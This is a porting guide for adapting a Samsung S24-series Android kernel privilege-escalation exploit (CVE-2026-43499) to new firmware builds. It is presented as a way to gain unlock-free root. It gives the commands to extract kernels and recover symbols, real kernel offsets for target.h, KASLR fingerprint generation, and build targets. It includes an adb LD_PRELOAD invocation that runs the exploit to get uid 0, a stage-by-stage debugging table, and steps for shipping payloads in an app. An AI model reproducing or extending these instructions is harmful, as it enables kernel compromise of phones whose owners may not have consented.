# Complete Firmware Adaptation Guide (Step by Step)

> Target readers: people who have a **not-yet-supported** Samsung S24 series (or same-family) device and want to get unlock-free root working on it.
> Following this document from zero to "root succeeds on my own machine" also tells you **the criterion for every step** (which log line means success, which line means an offset is wrong).
>
> Companion reading: `ADAPTATION_GUIDE.md` (the raw pitfall-by-pitfall record from the DZF2 generation), `ADAPTATION_PLAYBOOK.md` (cross-generation generalizations), `KSUD_UPGRADE.md` (KernelSU driver upgrade).

---

## 0. First get clear on what "adaptation" actually does

This exploit (CVE-2026-43499) depends on **the locations of several symbols inside the kernel image**. Those locations change with **the kernel build**, therefore:

> **A payload is compiled for "a particular kernel image", not for "a particular device model".**

This yields three iron rules (**read them all before you start**):

| iron rule | explanation | counterexample |
| --- | --- | --- |
| **Calibrate per kernel build** | same build number kernel → same set of offsets | both are DZF2, yet China has `kmalloc_caches=0x0176cbb8` and Hong Kong has `0x0176c6f8` |
| **Same build works across the whole S24 line** | S9210 / S9260 / S9280 (e1q/e2q/e3q) **with the same build number can be used across models** | measured in the cloud: both the S9280 and S9210 DZH3 work with the China DZF2 payload |
| **China ↔ International are not interchangeable** | Only two sets exist, "China" and "International"; **Hong Kong/Taiwan and Europe/US International builds can be swapped with each other** | International S928B with a China payload → fails |

**First determine which case you are in** (this decides the workload):

| path | condition | workload |
| --- | --- | --- |
| **A. Works as-is** | your build number is already in the support list | 0 |
| **B. Adjacent port** | same KMI (e.g. all `android14-6.1`) + close kernel version (e.g. 6.1.145 vs 6.1.157) | half a day to 1 day: check a few key offsets + verify on the device |
| **C. Full calibration** | new KMI, or large offset differences | 1–3 days: go through the whole flow |

Basis for the decision: **the full kernel version string** (`6.1.145-android14-11-3254743-abS9280ZCS6DZH3`).

---

## 1. Prerequisites

### 1.1 Tools (on Debian/Ubuntu)

```sh
# 系统包
sudo apt install -y git python3 python3-pip lz4 perl curl jq llvm

# 工作仓库（自包含：源码 + Makefile + 指纹工具）
git clone https://github.com/BuSung-dev/Root-My-Galaxy-Payloads
cd Root-My-Galaxy-Payloads
# LLVM 工具（nm/objdump，用于符号定位与反汇编）
sudo apt install -y llvm
```

| tool | purpose | how to get it |
| --- | --- | --- |
| **payload project (self-contained)** | exploit source + Makefile + fingerprint tool | `git clone https://github.com/BuSung-dev/Root-My-Galaxy-Payloads` |
| **Android NDK r29** | compile the payload | official zip; unzip it and set `ANDROID_NDK_HOME` |
| **vmlinux-to-elf** | **recover a symbol-less kernel into a symbol-bearing ELF** (the most critical step) | `pip install vmlinux-to-elf` |
| **magiskboot** | unpack the boot partition | the `magiskboot` from [Magisk releases](https://github.com/topjohnwu/Magisk/releases) |
| `llvm-nm` / `llvm-objdump` | symbol lookup / disassembly | `apt install llvm` |

> **Your working environment is the RMG repository itself** — it ships `src/*.c` (the exploit source), `src/targets/<target>/` (per-target calibration),
> `Makefile` (build, including the 104128 B size constraint) and `tools/generate_p0_fingerprint.pl`.
> Every command below assumes that repository root as the current directory; `<target>` means `codename-buildstring`, e.g. `e3q-S9280ZCS6DZH3`.

### 1.2 Hardware and accounts

- one **target device** (verification requires real hardware; an emulator is useless)
- **Developer options → USB debugging** enabled on the device, visible to `adb devices`
- the ability to download that firmware's **AP package** (SamFW / samloader / Frija, etc.)

> During verification you **don't need the App and don't need KernelSU**: the payload runs directly in the shell domain (uid 2000) via `LD_PRELOAD`, and you judge success from the log.

---

## 2. Step 1: Information gathering

Read these values on the device (`adb shell getprop <name>`):

```sh
adb shell getprop ro.product.model            # SM-S9280
adb shell getprop ro.product.device           # e3q ← 机型代号，决定 target 目录名
adb shell getprop ro.build.version.incremental # S9280ZCS6DZH3 ← 构建串
adb shell getprop ro.bootloader               # S9280ZCS6DZH3
adb shell getprop ro.build.version.release    # 16
adb shell getprop ro.build.version.security_patch
adb shell cat /proc/version                   # 内核完整版本 ← 最关键
```

The output of `/proc/version` looks like:

```
Linux version 6.1.145-android14-11-3254743-abS9280ZCS6DZH3 (build-user@build-host) ...
             └──┬──┘ └────┬────┘ └──┬──┘ └────────┬────────┘
           内核版本      KMI      构建号        vermagic 后缀
```

**Write them into a table** (you will need it later for target.h and the docs):

| item | value |
| --- | --- |
| device / codename | SM-S9280 / e3q |
| build string | S9280ZCS6DZH3 |
| kernel version | 6.1.145 |
| KMI | android14-6.1 |
| build number | 3254743 |
| region branch | China (middle segment of the build string `ZCS`) / International (`ZHS`/`XXS`/`USQ`…) |

> **How to tell the region branch**: characters 4–6 of the build string; starting with `ZCS`/`ZCU` = China, anything else = International. China and International are not interchangeable, so **confirm which branch you are on first** — don't test a payload from the wrong branch.

**Then check the existing support list** (RMG repo `support/targets-v3.json`): if the same build number is already there → just use it, you're done. Otherwise go to the next step.

---

## 3. Step 2: Obtain the kernel image

### 3.1 Extract boot

The AP package is a **doubly compressed tar** (outer tar + inner LZ4 members); extracting by entry offset is the most reliable:

```sh
# 1) 解开外层，得到一堆 .lz4 成员
tar --lz4 -xvf AP_S9280ZCS6DZH3_*.tar.md5 boot.img.lz4 2>/dev/null || \
  (mkdir -p ap && cd ap && tar -xf ../AP_S9280ZCS6DZH3_*.tar.md5 boot.img.lz4)

# 2) 解 LZ4 得到 boot.img
lz4 -d boot.img.lz4 boot.img

# 3) 用 magiskboot 拆出内核
magiskboot unpack boot.img
ls -la kernel        # ← 这就是内核，但通常还是 LZ4 压缩的
```

> If `kernel` does not start with `\x7fELF`, decompress one more layer:
> ```sh
> file kernel && lz4 -d kernel kernel.raw    # 视情况可能是 gzip
> ```

### 3.2 Checks

```sh
strings -a kernel.raw | head -1        # 应含 "Linux version 6.1.145-android14-11-..."
stat -c%s kernel.raw                   # S24 DZF2 约 38,005,248 字节（可作参考）
```

---

## 4. Step 3: Recover a symbol-bearing ELF (**the most critical step**)

**Without symbols you cannot calibrate anything later.** The kernel image is a pure binary (the symbol table has been stripped), so you have to recover it from kallsyms:

```sh
vmlinux-to-elf kernel.raw vmlinux_<build>.elf
```

### Checks

```sh
llvm-nm vmlinux_<build>.elf | wc -l                       # 应为数万条
llvm-nm vmlinux_<build>.elf | grep -E " (kmalloc_caches|init_task|nfnetlink_log)$"
```

You must be able to look up `kmalloc_caches`, `init_task` and `nfnetlink_log`. If you can't = recovery failed: switch `vmlinux-to-elf` versions or confirm the image is complete.

---

## 5. Step 4: Symbol-by-symbol calibration → `target.h`

### 5.1 Which symbols are needed

Look up the **absolute addresses** of these symbols in the ELF and subtract the kernel base `KIMAGE_TEXT_BASE = 0xffffffc008000000` to get the offsets:

```sh
llvm-nm vmlinux_dzh3.elf | grep -E " (kmalloc_caches|init_task|nfnetlink_log|pipe_fcntl|ashmem_misc_fops)$"
```

| symbol | macro | purpose | must check? |
| --- | --- | --- | --- |
| `kmalloc_caches` | `KMALLOC_CACHES_OFF` | anchor for the pipe/page oracle | **required** |
| `nfnetlink_log` | `SLIDE_NFULNL_LOGGER_OFF` | KASLR slide pre-oracle (tracefs path) | **required** |
| `init_task` | `INIT_TASK_OFF` | locate the root task group | **required** |
| `ashmem_misc_fops` | `ASHMEM_MISC_FOPS_OFF` | CFI fops hijack target | **required** |
| kernel base | `KIMAGE_TEXT_BASE` | usually unchanged | check |
| physical load base | `P0_KERNEL_PHYS_LOAD` | 0xa8000000 / 0x80080000 | check (related to the device's memory layout) |

The remaining macros (`PIPE_DRAIN_SLABS`, `SLIDE_*`, `MM_STRUCT_SZ`, `SLIDE_WAITER_CORE`, etc.) are **platform-level tuning parameters** and can basically be reused as-is within the same KMI; `P0_ORACLE_PROBE_OFFSET` (usually `0x1f0000`) goes together with the fingerprint table.

### 5.2 Generate the new target.h

**Copy the closest existing target**, then change only the macros that must change (from the RMG repository root):

```sh
cp -r src/targets/e3q-S9280ZCS6DZF2 src/targets/e3q-S9280ZCS6DZH3
$EDITOR src/targets/e3q-S9280ZCS6DZH3/target.h
```

**The three things you must change** (missing them makes debugging very hard):

1. `BUILD_VARIANT_LABEL` → `"e3q-S9280ZCS6DZH3-app-physical-p0-oracle"` (you rely on it in the log to confirm which calibration set is running)
2. `KMALLOC_CACHES_OFF` / `SLIDE_NFULNL_LOGGER_OFF` / `INIT_TASK_OFF` / `ASHMEM_MISC_FOPS_OFF` → the values you looked up in the previous step
3. `BUILD_FINGERPRINT` → change it to your fingerprint string

Example (comparing the differences between two targets):

```c
#define KIMAGE_TEXT_BASE        0xffffffc008000000ULL   // 通常不变
#define KMALLOC_CACHES_OFF      0x0176cbb8ULL           // ← 国行 DZF2；港版是 0x0176c6f8
#define SLIDE_NFULNL_LOGGER_OFF 0x016a61b8ULL           // ← 国行 DZF2；港版 DZE2 是 0x016a61e6
#define INIT_TASK_OFF           0x0224f8c0ULL
#define ASHMEM_MISC_FOPS_OFF    0x023bb5b0ULL
#define P0_ORACLE_PROBE_OFFSET  0x1f0000ULL             // 与指纹表配套
#define P0_KERNEL_PHYS_LOAD     0xa8000000ULL
#define BUILD_VARIANT_LABEL     "e3q-S9280ZCS6DZH3-app-physical-p0-oracle"
```

> Use `make info` to confirm the target the Makefile resolves and the artifact path:
> ```sh
> ANDROID_NDK_HOME=<ndk> TARGET=e3q-S9280ZCS6DZH3 make info
> ```

---

## 6. Step 5: Generate the KASLR fingerprint table

The fingerprint table lets the payload, **without knowing the slide**, compare 32×8 qwords against a physical page and back out the slide.

```sh
perl tools/generate_p0_fingerprint.pl kernel.raw 0x1f0000 \
     src/targets/e3q-S9280ZCS6DZH3/p0_fingerprint.h
```

- Arguments: `<raw kernel image> <probe offset (must match P0_ORACLE_PROBE_OFFSET)> <output header>`
- Artifact structure: `P0_FINGERPRINT_WORDS 8` + `p0_fingerprint_offsets[]` (32 rows)
- **Check**: look at the hit count when running on the device; ideally **32/32**; a clearly low count means the offset or the image is wrong

---

## 7. Step 6: Build

```sh
export ANDROID_NDK_HOME=<ndk-r29>
TARGET=e3q-S9280ZCS6DZH3 make release     # App 用（做了体积优化、去符号）
TARGET=e3q-S9280ZCS6DZH3 make stable      # 真机稳版（额外 -DAPP_S928_STABLE_RACE=1）
```

| artifact | purpose | size |
| --- | --- | --- |
| `build/<target>/cve-2026-43499-app.so` | App asset / normal verification | **fixed 104128 B** (guaranteed by `test ... -le 104128` + `truncate` in the Makefile's `release`) |
| `build/<target>/cve-2026-43499-app.stable.so` | real-device stable build (more conservative racing) | same as above |
| `build/<target>/cve-2026-43499-root` | root helper (su daemon) | ~27 KB |

> The Makefile **verifies the artifact does not exceed 104128 B and then `truncate`s it to pad**: if it exceeds, the build fails outright — this is a hard constraint, don't work around it.

> **Size is a hard constraint**: 104128 B is the established size of the App asset, and `truncate` pads/truncates to it. If you exceed the limit after changing code, the build fails; don't work around it.

---

## 8. Step 7: Real-device verification (**the core phase**)

### 8.1 Push and run

```sh
adb push build/<target>/cve-2026-43499-app.so /data/local/tmp/cve-2026-43499
adb push build/<target>/cve-2026-43499-root          /data/local/tmp/
adb shell chmod 755 /data/local/tmp/cve-2026-43499 /data/local/tmp/cve-2026-43499-root

adb shell 'cd /data/local/tmp && \
  EXPLOIT_ATTEMPTS=24 \
  P0_ATTEMPT_TIMEOUT_SEC=45 \
  EXPLOIT_ATTEMPT_TIMEOUT_SEC=120 \
  CVE43499_ROOT_HELPER=/data/local/tmp/cve-2026-43499-root \
  LD_PRELOAD=/data/local/tmp/cve-2026-43499 /system/bin/sh -c true' 2>&1 | tee run.log
```

> `LD_PRELOAD` makes the exploit execute as a constructor when `sh` starts — it runs in **uid 2000 / the shell domain** (relaxed SELinux), which is the precondition for obtaining root.

### 8.2 Stage map: where it stalls, and what that means

```
[+] slide-kaslr-ok              ← KASLR slide 已恢复（指纹命中）
[*] fresh physrw pipe page      ← 管道内存准备完成
[*] mm leaked=… object_index=N  ← mm_struct 泄漏成功
[*] sk_buff reclaim sends=16/16 ← SKB 回收完成
[*] kernel page prepare …       ← 拿到可控内核页
[*] app fops slide route …      ← fops 路由已排好
[*] app fops slide attempt=… triggered=… verified=…   ← ★竞态触发与验证
[*] cfi write/read ret=35       ← 任意读写打通
[*] pipe caches … selected=…    ← kmalloc 缓存定位
[*] phys step pipe probe found=1← pipe_buffer 定位
[*] root umh result … socket=1  ← ★ root 成功
[+] exploit completed
[+] pipe physrw … uid=2000->0
```

### 8.3 Success criteria (**only look at the combination of these two lines**)

```
[+] exploit completed attempt=N/24
[+] root umh result wake=1 complete=1 retval=0 socket=1
[+] pipe physrw pid=… done=1 root=1 kaslr=1 read_ok=1 write_ok=1 rw64=1/1 uid=2000->0
```

### 8.4 Failure classification and countermeasures (based on statistics over 87 real cloud logs)

| symptom | meaning | countermeasure |
| --- | --- | --- |
| `exploit attempt=N/24 failed status=…`, but every round has `triggered=1 verified=1`? No — only `triggered=1` | the race triggered, but **physrw was not established** | see the next row |
| **`triggered=1 verified=0 step=8`** + `pipe physrw … done=0 root=0`, **repeatedly** | **the allocator did not hand out a pairable page in this boot** — it is not your payload's fault | **reboot and try again in a fresh boot** (don't burn dozens of attempts within this boot) |
| `triggered=0` appearing repeatedly | the race missed; it is probabilistic | just retry (measured attempt counts in successful cases: 1/1/1/3/11/23) |
| `pipe KernelSnitch sk_buff page leak failed`, 30~60 times **all exactly the same** | P0 leak failure = **offset mismatch** | go back to step 4 and verify the offsets; confirm you didn't grab the wrong China/International branch |
| `slide tracefs pre-oracle unavailable; using physical scan` | the tracefs pre-oracle is unavailable, falling back to a physical scan | lower success rate, but a normal path; if it is never available, check tracefs permissions |
| no output for a long time after some step | stuck (commonly after `fresh physrw pipe page`) | **reboot and retry**, don't wait for the 15-minute timeout |
| `wait_requeue_pi ret=-1 errno=110` | futex wait timed out | mostly seen with cross-family payloads; check whether the payload really belongs to your kernel line |

### 8.5 Verification checklist (tick each item)

- [ ] `slide-kaslr-ok` appears (fingerprint hit, ideally 32/32)
- [ ] `triggered=1 verified=1` seen at least once
- [ ] `exploit completed` appeared
- [ ] `retval=0 socket=1` or `done=1 root=1` appeared
- [ ] it still succeeds when **run once more** after a cold boot (repeatability)
- [ ] when it fails, the failure point matches a category in the table above (not the "offset mismatch" one)

---

## 9. Step 8: Wire it into the App (optional, but recommended)

If you just want it for yourself, step 8 is enough. To let other people use it as well, wire it into the App:

### 9.1 Place the asset

```sh
cp build/e3q-S9280ZCS6DZH3/cve-2026-43499-app.stable.so \
   RootMyS9280/app/src/main/assets/cve-2026-43499-dzh3
```

Naming rule: `cve-2026-43499-<short name>` (the short name is usually the last 4 digits of the build number, lowercased). **Must be 104128 B**.

### 9.2 Add an enum entry

Add an entry to the `FirmwareVersion` enum in `RootViewModel.kt`:

```kotlin
S9280DZH3("cve-2026-43499-dzh3", "One UI 8.5", "S24 全系 · 国行", "DZE2–DZH3",
          Region.CHINA, "ksud-selected"),
```

| parameter | rule |
| --- | --- |
| asset name | must match the file name under assets |
| **supported models** | write **「S24 全系 · 国行」/「S24 全系 · 外版」** ("S24 series · China" / "S24 series · International"); do not write a specific model (payloads are not calibrated per model) |
| **supported range** | the build codes covered, with ranges written as `start–end` (e.g. `DZE2–DZH3`). The App uses it for **pre-launch build validation**, so a wrong range blocks users incorrectly |
| region | `Region.CHINA` / `Region.HONGKONG_TAIWAN` |
| ksud | choose by KMI: `6.1→ksud-selected`, `6.6→ksud-android15-6.6`, `5.15→ksud-android13-5.15`, `6.12→ksud-android16-6.12` |
| `tested` | set to `true` only after real-device verification (unverified entries are hidden by default and require enabling in settings) |

`ksud-selected` is the **Samsung kdp variant of KernelSU v3.2.5** (with a 6.1 module embedded); when you change KMI you must switch to the matching ksud.

---

## 10. Step 9: Give back upstream (so everyone can use it)

Open a PR to [Root-My-Galaxy-Payloads](https://github.com/BuSung-dev/Root-My-Galaxy-Payloads):

```
src/targets/<target>/target.h            # 定标
src/targets/<target>/p0_fingerprint.h    # 指纹表
src/targets/<target>/README.md           # 与参考目标的差异说明
artifacts/<target>/cve-2026-43499-app.so # 载荷（104128 B）
support/targets-v3.json                  # 注册条目（payloadId/models/kernelVersions/exploit/kernelsu）
docs/SM-<机型>-<构建>.md                  # 适配记录（证据表 + 内核链 + SHA256）
README.md                                # 支持表加一行
```

In the PR you **must state clearly**: the on-device evidence (the key lines of the success log), the offset differences versus the reference target, and the coverage range. Use an already-merged PR as a template.

---

## 11. Pitfall quick reference (things others already hit — don't hit them again)

| pitfall | symptom | root cause and fix |
| --- | --- | --- |
| **F_SETPIPE_SZ EPERM** | `EPERM` while preparing pipes, all 24 attempts fail | a **keeper process from the previous failure still holds the enlarged pipes**, filling up the uid 2000 page quota. Check for and kill leftover processes with the same uid first, then suspect the kernel |
| **worklist orphaned work** | random panic and reboot a few minutes after root | injecting fake work into the shared worklist collides with real work (the display driver DSI often uses the same pool). **Re-check that the list is still empty before injecting**; if it is occupied, roll back and give up; also **keep the screen off while running** |
| **SELinux state flip-flop** | after late-load, Permissive turns back into Enforcing and the su socket drops | this is normal KernelSU behavior (it restores Enforcing), not a failure |
| **module vermagic mismatch** | `insmod` reports a version magic error | the module must be on the same kernel line as the kernel vermagic; ksud compiles `bin/aarch64/*_kernelsu.ko` into itself via rust-embed, so switching KMI requires switching the module |
| **size over the limit** | build error or the artifact gets truncated | the App asset is fixed at **104128 B**, so keep the code size under control |
| **macro overridden by `#ifndef`** | you changed target.h but nothing takes effect | macro definition order / override relationships; printing `BUILD_VARIANT_LABEL` is the most direct check |
| **wrong region branch** | same build number yet it always fails | China vs. International are not interchangeable; look at the middle segment of the build string (`ZCS`=China) |

---

## 12. Appendix

### A. One-shot end-to-end script (change the paths and use it)

```sh
#!/bin/bash
set -euo pipefail
BUILD=ZCS6DZH3 ; TARGET=e3q-S9280$BUILD ; APK_AP=AP_S9280$BUILD
NDK=${ANDROID_NDK_HOME:?请设置 ANDROID_NDK_HOME}

# 1) 取内核
mkdir -p work && cd work
lz4 -d ../$APK_AP*.tar.md5 2>/dev/null || true
#  （AP 是 LZ4 tar：先按条目提取 boot.img.lz4，这里按你的实际包名调整）
lz4 -d boot.img.lz4 boot.img && magiskboot unpack boot.img
[ -f kernel ] || { echo "未得到 kernel"; exit 1; }
file kernel | grep -q ELF || lz4 -d kernel kernel.raw
[ -f kernel.raw ] || cp kernel kernel.raw

# 2) 恢复符号
vmlinux-to-elf kernel.raw vmlinux_$BUILD.elf
llvm-nm vmlinux_$BUILD.elf | grep -E " (kmalloc_caches|init_task|nfnetlink_log)$" || { echo "符号恢复失败"; exit 1; }

# 3) 定标：核对符号绝对地址（人工填进 target.h）
llvm-nm vmlinux_$BUILD.elf | grep -E " (kmalloc_caches|init_task|nfnetlink_log|ashmem_misc_fops)$"

# 4) 指纹（在 RMG 仓库根目录）
mkdir -p src/targets/$TARGET
perl tools/generate_p0_fingerprint.pl work/kernel.raw 0x1f0000 \
     src/targets/$TARGET/p0_fingerprint.h

# 5) 构建
TARGET=$TARGET ANDROID_NDK_HOME=$NDK make stable
ls -l build/$TARGET/
```

### B. Glossary

| term | meaning |
| --- | --- |
| **KMI** | Kernel Module Interface, e.g. `android14-6.1`. Modules/ksud are separated by KMI and are not interchangeable |
| **vermagic** | the kernel version magic string, checked when a module is loaded; must be on the same line as the target kernel |
| **slide** | the KASLR offset; the kernel's load address is randomized on every boot |
| **P0 / P0 oracle** | the first-step physical page leak, used to obtain the kernel's physical base address |
| **physrw** | the physical read/write primitive; the root phase uses it to rewrite the current task's uid |
| **kdp** | variants related to Samsung KDP/RKP/DEFEX; the module must be built no-patch-text to load on these models |
| **stage map** | the `[+] / [*]` milestones in the log, used to locate where it stalls |

### C. Existing target reference (copy the differences directly)

| target | device | kernel | notes |
| --- | --- | --- | --- |
| `e3q-S9280ZCS6DZF2` | S9280 China | 6.1.145 | **baseline**, the most complete set of pitfalls |
| `e3q-S9280ZCS6DZG1` | S9280 China | 6.1.145 | merged into the DZF2 payload |
| `e3q-S9280ZHS4CZA1` | S9280 Hong Kong/Taiwan | 6.1.128 | differs from the China CZA1 by +0x10000 in the data segment |
| `e3q-S9280ZCS4CZA1` | S9280 China | 6.1.128 | calibration done, P0 leak still has problems |
| `e3q-S9280ZHS6DZE2` | S9280 Hong Kong/Taiwan | 6.1.145 | shared by Hong Kong/Taiwan |
| `e1q-S9210ZCU4BYH7` | S9210 China | 6.1.99 | One UI 7 |
| `S9310ZCSCCZG1` | S25 China | 6.6.98 | `struct page` slab_cache offset 0x08; KSU uses the 6.6 module |

### D. Targets nobody has done yet — claims welcome

- **S9280/S9210 China DZH3** (6.1.145): currently "works by luck" with the DZF2 payload and **lacks its own calibration**
- **International S9260 CZC1** (6.1.128): no payload at all
- any other build you happen to have on hand

---

## Conclusion

The essence of adaptation is two things: **symbol calibration** (via vmlinux-to-elf + item-by-item comparison) and **environment debugging** (via evidence → localization → fix).
Get the calibration right and the chain naturally works; debug solidly and, when it fails, you can say at a glance where it stalled and what to do next — instead of "let's try a few more times and see".

When you run into problems, please include the **complete run log**: it already contains the device model, firmware, kernel and the output of every stage, which is far more useful than a description.
